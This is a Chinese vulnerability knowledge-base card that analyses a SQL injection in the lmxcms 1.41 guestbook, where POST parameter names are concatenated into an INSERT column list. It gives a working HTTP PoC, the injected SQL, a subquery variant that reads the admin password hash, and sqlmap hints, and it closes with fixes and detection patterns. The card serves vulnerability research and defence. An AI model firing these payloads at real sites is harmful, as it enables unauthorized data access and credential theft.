---
id: web-generic-sqli-lmxcms-insert-column-key-values-injection
title: lmxcms 前台留言 INSERT 列名注入：只过滤值不过滤键，构造 time,ischeck)VALUES(...);# 注释掉后续 SQL
type: scenario
domain: web
path: web/generic/sqli
technique: insert-column-key-values-comment-injection
aliases:
- lmxcms 留言注入
- INSERT 列名注入
- POST 键名注入
- 参数名当列名
- time,ischeck
- filter 只过滤值
- addDB 键名拼接
tags:
- sqli
- php
- mysql
- insert
- identifier-injection
- key-injection
- comment
- code-audit
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: lmxcms 1.41（原文审计版本；未给出修复版本/完整区间）
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:27:37+08:00'
  notes: 已对照原文与61张截图核对：checkData 的 filter_strs/p(1,1,1)/delHtml 只处理值，addDB 以 $key 拼列名（图2-9）；修正了 PoC——原文截图（图15/16）实际参数名为 time,ischeck)VALUES(user(),1,1,1,1,1);#（值 1，Burp 折行显示易误读成 =VALUES），拼接后 ...ischeck)VALUES(...);#,time) VALUES(...)，已按截图改写正文/PoC/SQL示意；图17 留言列表回显 root@localhost 成立。按原文版本补设 lmxcms 1.41。dedup 最高候选均 new/related，非同一链。未验证点：未复现；SQL 列值与截图计数以原文为准。
---

## 一句话结论

lmxcms 前台留言板的 `checkData()` 对 POST 数据只按「值」做 `filter_strs`/`filter_sql`/`addslashes` 过滤，键名 `$k` 原样保留，随后 `addDB()` 把键名直接拼进 `INSERT INTO ...(字段列表)`；提交一个额外的 POST 参数名 `time,ischeck)VALUES(user(),1,1,1,1,1);#`（值给 1），键名会闭合字段列表并内联自己的 VALUES 行，`;` 结束注入的 INSERT、`#` 注释掉代码追加的 `,time)` 与原始 VALUES 行，从而完整控制 INSERT 内容，并在留言列表回读函数结果。

## 原理

- **过滤只作用于值**：`checkData()` 中 `$_POST = filter_strs($_POST)`（urlencode/去标签/替换 `%`）、`$data = p(1,1,1)`（`addslashes` + `filter_sql` 关键词黑名单），之后 `foreach($data as $k=>$v){ $data[$k]=string::delHtml($v); }`——三步都只处理数组的值 `$v`，键 `$k` 完全没变。
- **键名进入 SQL 标识符位置**：`addDB($tab,$data)` 遍历时 `$field[]=$key; $value[]="'$v'"`，再拼成 `INSERT INTO ".DB_PRE."$tab($field) VALUES($value)`。`$field` 中的键名没有加反引号、没有白名单，等价于把用户可控字符串放进 SQL 的列名列表。
- **闭合与注释**：PHP 会把 URL 编码的 `time%2Cischeck%29VALUES%28...%29%3B%23` 解析成键名 `time,ischeck)VALUES(...);#`。拼接后 SQL 形如 `INSERT INTO lmx_book(name,content,mail,tel,ip,time,ischeck)VALUES(...);#,time) VALUES('x',...)`，其中注入片段先用 `)` 闭合列名列表，紧跟的 `VALUES(...)` 提供自己的整行值，`;` 结束语句、`#` 把代码后续追加的 `,time)` 与原始 `VALUES('x',...)` 全部注释掉。
- **为什么能回显**：注入的 `VALUES(user(),1,1,1,1,1)` 把数据库函数结果写进 `name` 字段；留言列表页会展示新留言的姓名，因此页面直接出现 `root@localhost`，形成「写入-回读」的数据出口。同理可把 `user()` 换成 `(select ...)` 子查询或 `database()`。
- **前置校验不相关**：`is_ip` 只限制同一 IP 留言频率，不拦截参数结构；`$arr` 与 `$data` 合并后新键追加在末尾，正好位于代码补的 `time` 之前，使 `#` 注释策略成立。

## 触发条件

- lmxcms 前台留言功能开启（`Book` 控制器 `setBook` 可提交），且留言列表会展示 `name` 等字段。
- 后端按上述「键名直接拼列名」的 `addDB` 逻辑写库（文章审计版本 1.41）。
- 数据库账号对留言表有 INSERT 权限，MySQL 可用 `#` 行注释（默认支持）。
- 参数名可包含 `,`、`)`、`=`、`#` 等字符（PHP 对参数名解码后不做限制）。

## 利用步骤

1. 正常提交一次留言，抓包确认表结构：`INSERT INTO lmx_book(name,content,mail,tel,ip,time)`，并找到列表页回显位置。
2. 构造额外参数名注入：在原 POST 基础上追加参数（键名 URL 编码，值给 1）：
   `time,ischeck)VALUES(user(),1,1,1,1,1);#`
   键名里的 `)` 闭合列名列表，`;` 结束注入语句，`#` 把代码追加的 `,time)` 与原始 VALUES 注释掉。
3. 发送请求，观察返回的 SQL（若目标保留调试 echo）与「留言提交成功」提示。
4. 刷新留言列表，新增留言的姓名即为 `user()`/子查询结果；将 `user()` 换成 `(select user_ps from lmx_admin limit 1)` 等即可读管理员口令哈希。
5. 如使用 sqlmap，可把 `*` 标在额外参数名中（文章建议手注，避免大量垃圾数据）。

## PoC

```http
POST /index.php?m=Book&a=setBook HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=x&tel=x&mail=x&content=x&setbook=%E6%8F%90%E4%BA%A4&time%2Cischeck%29VALUES%28user%28%29%2C1%2C1%2C1%2C1%2C1%29%3B%23=1
```

解码后的注入键名：

```text
time,ischeck)VALUES(user(),1,1,1,1,1);#
```

拼接结果（示意）：

```sql
INSERT INTO lmx_book(name,content,mail,tel,ip,time,ischeck)VALUES(user(),1,1,1,1,1);#,time) VALUES('x','x','x','x','192.168.80.1','1','1649953447')
```

留言列表回显：

```text
留言姓名：root@localhost
留言内容：1
```

## 变体与关联

- 变体：`VALUES` 中的函数可换成 `database()`、`version()`、`(select 列 from 表 limit 1)` 等；也可利用报错函数做报错注入。
- 变体：同样「只过滤值不过滤键」的清理链出现在其它写库功能时，均可尝试把键名当列名注入。
- 关联：[[web-generic-sqli-insert-visible-field-function-readback]]（INSERT 值位置注入 + 字段回读，本卡是列名位置注入）；[[web-generic-sqli-beescms-admin-ajax-order-table-field-update-injection]]（UPDATE 的 table/field 标识符注入，同属标识符不可参数化问题）；[[web-generic-sqli-lmxcms-search-remen-boolean-length-blind]]（同 CMS 的搜索参数数字型注入）。

## 检测与防御

- 修复：写库函数改为字段白名单映射（`in_array($key, [...])`），列名用反引号包裹且只允许预定义字段；值用参数化/预处理；不要把 `$_POST` 的键当作 SQL 列名。
- 输入层：对参数名做严格正则（`^[a-zA-Z0-9_]+$`），拒绝包含 `,`、`)`、`=`、`#`、空格等字符的键。
- 检测：请求体中出现带 SQL 标点/注释符的参数名（`%2C`、`%29`、`%23`、`VALUES(`）；INSERT 语句的字段列表出现函数或子查询；留言表出现姓名是数据库函数结果（`root@localhost` 等）的记录。
- 监控：留言板提交频率、异常参数结构与数据库错误日志；对写库 SQL 做审计。
